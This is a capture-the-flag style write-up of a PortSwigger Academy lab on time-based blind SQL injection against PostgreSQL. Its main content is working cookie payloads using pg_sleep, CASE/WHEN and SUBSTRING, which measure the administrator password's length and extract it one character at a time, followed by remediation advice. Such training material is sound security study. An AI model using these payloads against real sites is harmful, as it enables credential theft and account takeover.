# Lab: Blind SQL injection with time delays and information retrieval
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-exploiting-blind-sql-injection-by-triggering-time-delays/sql-injection/blind/lab-time-delays-info-retrieval)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (Blind / Time-based)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection

---

## Lab Description
This lab contains a blind SQL injection vulnerability. The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie. The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows or causes an error. However, since the query is executed synchronously, it is possible to trigger conditional time delays to infer information. We need to retrieve `username` and `password` from the `users` table to log in to the `administrator` account.

---

> [!NOTE]
> **Tooling Note:**  
> In this write-up, I am using **[opentrap](https://opentrap.github.io/opentrap/)** (an open-source project inspired by Burp Suite) to leverage its Intruder capabilities without the heavy request-throttling imposed by Burp Suite Community Edition.  
> You can effortlessly follow along using **Burp Suite Professional**, the **Turbo Intruder** extension, or by writing your own automation script (a ready-to-use Python script is provided in Section 3 of this document).

> [!IMPORTANT]
> **Database Note (PostgreSQL):**  
> All SQL payloads in this write-up are tailored for **PostgreSQL** (using stacked queries with `;` encoded as `%3b`, `pg_sleep()`, and `SUBSTRING()`). Other database engines such as Oracle, MySQL, or Microsoft SQL Server use different syntax and sleep functions (e.g., `SLEEP()`, `WAITFOR DELAY`).  
> **How to fingerprint PostgreSQL:** When an application suppresses both page differences and error messages, you can confirm PostgreSQL by injecting `'%3bSELECT+pg_sleep(5)--` and checking if the response pauses for 5 seconds.

---

## 1. Analysis

- **Vulnerable Parameter:** `TrackingId` cookie (sent via `Cookie: TrackingId=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT TrackingId FROM tracking WHERE TrackingId = '<COOKIE_VALUE>';
  ```
- **Detection & Time-based Behavior:**
  - Every request containing the `TrackingId` cookie triggers a synchronous backend database query.
  - Query results are never reflected in the HTML response, and the server suppresses any error pages even when a query fails.

Because neither content differences nor error messages are available, we rely on conditional SQL time delays (`pg_sleep`) inside a `CASE / WHEN` statement to infer data bit by bit based on how long the server takes to respond.

---

## 2. Exploitation

### Step 1: Checking for visible errors or Boolean differences
First, we compare a normal cookie value against one containing an unbalanced single quote (`'`) to see if the application reveals syntax errors or alters its response.

- **Normal request:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz; session=...
  ```

  ![Step 1](images/step1_1.png)

- **Syntax-breaking request:**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'; session=...
  ```


![Step 1](images/step1_2.png)

  - **Result:** Although the second payload breaks the SQL syntax, both requests return identical `200 OK` responses with no visible differences. This confirms that error-based and Boolean-based techniques cannot be used here.

---


### Step 2: Verifying conditional time delays with `pg_sleep()`
Next, we test stacked queries using `%3b` (URL-encoded `;`) alongside a `CASE / WHEN` block and PostgreSQL's `pg_sleep()` function to confirm we can control the response time.

- **Testing FALSE condition (no time delay):**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'%3bSELECT+CASE+WHEN+(1=2)+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END--+-; session=...
  ```
  - **Result:** The server responds in `1155 ms` because the condition is false and only `pg_sleep(0)` runs.

  ![Step 2](images/step2_1.png)

- **Testing TRUE condition (5-second time delay):**
  ```http
  GET / HTTP/1.1
  Cookie: TrackingId=xyz'%3bSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END--+-; session=...
  ```
  - **Result:** The server responds in `6184 ms` because `pg_sleep(5)` is triggered before the response is returned.

$\Rightarrow$ This confirms that the `TrackingId` cookie is concatenated directly into the backend query without sanitization, and we can use response latency inside a `CASE / WHEN` clause as our time-based oracle.

![Step 2](images/step2_2.png)

---

### Step 3: Determining the password length
Next, we determine how many characters long the administrator's password is. This tells us the exact boundary for the character-by-character extraction step.

- **Payload:**
  ```sql
  xyz'%3bSELECT+CASE+WHEN+((SELECT+LENGTH(password)+FROM+users+WHERE+username='administrator')=§1§)+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END--+-
  ```
- **Intruder / Opentrap Configuration:**
  - **Attack Type:** `Sniper`
  - **Payload Marker:** Set on the comparison integer (`§1§`).
  - **Payload Options:** Numbers from `1` to `100`, step `1`.
  - **Detect:** Sort the responses list by `Time`. The response for length `20` stands out, taking significantly longer to arrive at `6182 ms`.

- **Result:** Payload `20` had the longest response time at `6182 ms`, while all other payloads returned in under 2 seconds.  
  $\Rightarrow$ The administrator's password is confirmed to be exactly **20 characters** long.

![Step 3](images/step3.png)

---

### Step 4: Extracting the password character by character
With the password length established, we iterate through each position (from 1 to 20) and test against alphanumeric characters using the `SUBSTRING()` function.

- **Payload:**
  ```sql
  xyz'%3bSELECT+CASE+WHEN+((SELECT+SUBSTRING(password,§1§,1)+FROM+users+WHERE+username='administrator')='§a§')+THEN+pg_sleep(5)+ELSE+pg_sleep(0)+END--+-
  ```
- **Intruder / Opentrap Configuration:**
  - **Attack Type:** `Cluster Bomb`
  - **Payload 1 (Character Index):** Numbers from `1` to `20`, step `1`.
  - **Payload 2 (Candidate Character):** Alphanumeric character set (`a-z`, `0-9`) (the lab hints that the password consists solely of lowercase alphanumeric characters).
  - **Detect:** Exactly 20 payloads trigger the 5-second delay.

- **Result:** Sorting the responses table by `Time` highlights 20 payloads that took noticeably longer than the rest (over 6 seconds). Ordering those matching characters from position 1 to 20 reconstructs the full password: `gw221d5ialiorywbcukb`.

![Step 4](images/step4.png)

---

### Step 5: Logging in as the administrator
With the extracted password `gw221d5ialiorywbcukb`:
1. Navigate to the `/login` endpoint.
2. Submit the username `administrator` alongside the recovered password.
3. The application authenticates our session with administrative privileges, and the lab banner updates to **Solved**.

![Step 5](images/step5.png)

---

## 3. Automation Script
For those who do not have access to Burp Suite Professional or prefer command-line automation over GUI tools like Opentrap, a complete Python exploit script is provided in the [`script/`](script/) directory:
- **File:** [`script/exploit.py`](script/exploit.py)
- **Description:** Automates Time-based verification, dynamically determines the administrator's password length, and extracts each character using Time-based blind SQL injection.

![Script result](images/script.png)

---

## 4. Impact
- **Sensitive Data Exfiltration:** Even without in-band output, error messages, or Boolean content differences, an attacker can extract confidential information by measuring conditional time delays.
- **Administrative Account Compromise:** By retrieving password hashes or plaintext credentials from the database, attackers can gain full unauthorized control over the web application.

---

## 5. Remediation
- **Parameterized Queries (Prepared Statements):** Bind all user input using query parameters instead of joining strings directly into SQL queries. This rule applies to cookies and HTTP headers just as much as form fields, ensuring the database treats incoming data strictly as literal values rather than executable commands.
- **Strict Input Validation:** Enforce an allowlist or regex format check on the `TrackingId` cookie to drop malformed requests containing unexpected characters before they reach the database.
- **Principle of Least Privilege:** Restrict the web application database account to only the tables it requires. An analytics tracking feature should never have read access to sensitive tables like `users`.
